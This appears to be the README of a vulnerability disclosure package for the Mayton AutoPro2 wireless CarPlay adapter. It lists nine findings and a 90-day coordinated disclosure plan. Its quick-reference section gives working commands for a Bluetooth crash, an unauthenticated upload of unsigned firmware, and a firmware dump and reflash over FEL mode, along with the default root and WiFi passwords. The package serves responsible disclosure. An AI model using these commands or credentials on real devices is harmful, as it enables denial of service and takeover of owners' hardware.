# Mayton AutoPro2 Security Research - Disclosure Package

**Research Period:** 2026-01-11 to 2026-01-12
**Target:** Mayton AutoPro2 Wireless CarPlay Adapter
**Firmware:** 24010615.2601.1

---

## Summary

This package contains the complete security assessment of the Mayton AutoPro2 Wireless CarPlay Adapter. A total of **9 vulnerabilities** were identified, including 4 critical severity issues.

## Vulnerability Count by Severity

| Severity | Count |
|----------|-------|
| Critical | 4 |
| High | 3 |
| Medium | 2 |
| **Total** | **9** |

## Files in This Package

| File | Purpose |
|------|---------|
| `vendor-security-advisory.md` | Complete vendor disclosure document |
| `cve-submissions.md` | MITRE CVE submission templates |
| `README.md` | This file |

## Related Documentation

| File | Location |
|------|----------|
| Detailed findings | `NOTES/findingslist.md` |
| Attack surface analysis | `NOTES/attack-surface.md` |
| Research leads | `NOTES/leads.md` |
| RFCOMM crash analysis | `NOTES/rfcomm-crash-finding.md` |
| CGI test plan | `NOTES/cgitestplan.md` |
| CDC/USB mode analysis | `NOTES/cdc-mode.md` |

## Proof of Concept Code

| Script | Vulnerability | Location |
|--------|---------------|----------|
| bt-dos-poc.py | VULN-001 (BT DoS) | `payloads/` |
| lylink_probe.py | Protocol research | `scripts/` |
| hfp_at_fuzz.py | HFP fuzzer (ruled out) | `scripts/` |

## Evidence Files (on Kali)

| File | Description |
|------|-------------|
| `/home/nigel/autopro/dump/spinor-full.bin` | Original firmware backup (16MB) |
| `/home/nigel/autopro/dump/spinor-modified.bin` | Modified firmware with backdoor |
| `/home/nigel/autopro/dump/fs1/` | Extracted rootfs |
| `/home/nigel/autopro/dump/fs2/` | Extracted /mnt/customer apps |
| `/home/nigel/autopro/dump/fs3/` | Extracted /mnt/backup |

## Quick Reference - Critical Findings

### 1. Bluetooth DoS (VULN-001)
```bash
# Trigger device BT stack crash
sudo rfcomm connect 0 14:85:54:03:1F:B7 1 &
sleep 2 && echo "CRASH" > /dev/rfcomm0
# Device BT stack crashes, requires power cycle
```

### 2. Unsigned Firmware Upload (VULN-003)
```bash
# Upload firmware (must contain magic 0xAA55A55A and "ly2601")
curl -X POST -F "file=@malicious.swu" \
  "http://192.168.1.101/cgi-bin/index.cgi?id=upload"
# No authentication, no signature verification
```

### 3. FEL Mode Access (VULN-004)
```bash
# Hold reset button while plugging in USB
# Device enters FEL mode (1f3a:efe8)
xfel spinor read 0 16777216 dump.bin  # Dump firmware
xfel spinor write 0 modified.bin      # Flash modified firmware
```

### 4. Default Credentials (VULN-005)
```
Root password: tina
WiFi PSK: 88888888
```

## Tested Attack Vectors - Results

| Vector | Result |
|--------|--------|
| RFCOMM DoS | **CONFIRMED** - Persistent BT crash |
| RFCOMM RCE | Not achieved (DoS only) |
| HFP AT Fuzzing | **RULED OUT** - 344 payloads, 0 crashes |
| recv() overflow | **RULED OUT** - Proper buffer allocation |
| CGI command injection | **RULED OUT** - All system() hardcoded |
| CGI firmware upload | **CONFIRMED** - No auth, no signature |
| FEL firmware mod | **CONFIRMED** - Full RW access |
| AirPlay/Airborne | **UNCONFIRMED** - SDK dated Jan 2024, likely vulnerable |

## Disclosure Status

| Step | Status | Date |
|------|--------|------|
| Vulnerability discovery | Complete | 2026-01-11 |
| Root cause analysis | Complete | 2026-01-11 |
| Documentation | Complete | 2026-01-12 |
| Vendor identification | Partial | - |
| Vendor notification | Pending | - |
| CVE submission | Pending | - |
| Public disclosure | Planned | +90 days |

## Next Steps

1. [ ] Identify vendor security contact (Lylink/Liaoyuan)
2. [ ] Send vendor-security-advisory.md to vendor
3. [ ] Submit CVE requests to MITRE
4. [ ] Monitor for vendor response (7-day acknowledgment deadline)
5. [ ] Coordinate patch release timeline
6. [ ] Prepare public disclosure (90-day deadline)

## Research Notes

- Device is white-label product sold under multiple brands
- Lylink/Liaoyuan appears to be the OEM manufacturer
- Firmware based on TinaLinux (Allwinner OpenWRT fork)
- CarPlay implementation uses Apple SDK (pre-Airborne patches)
- Bluetooth stack is BlueZ 5.63 fork with custom btapp
- No prior security research found for this product family
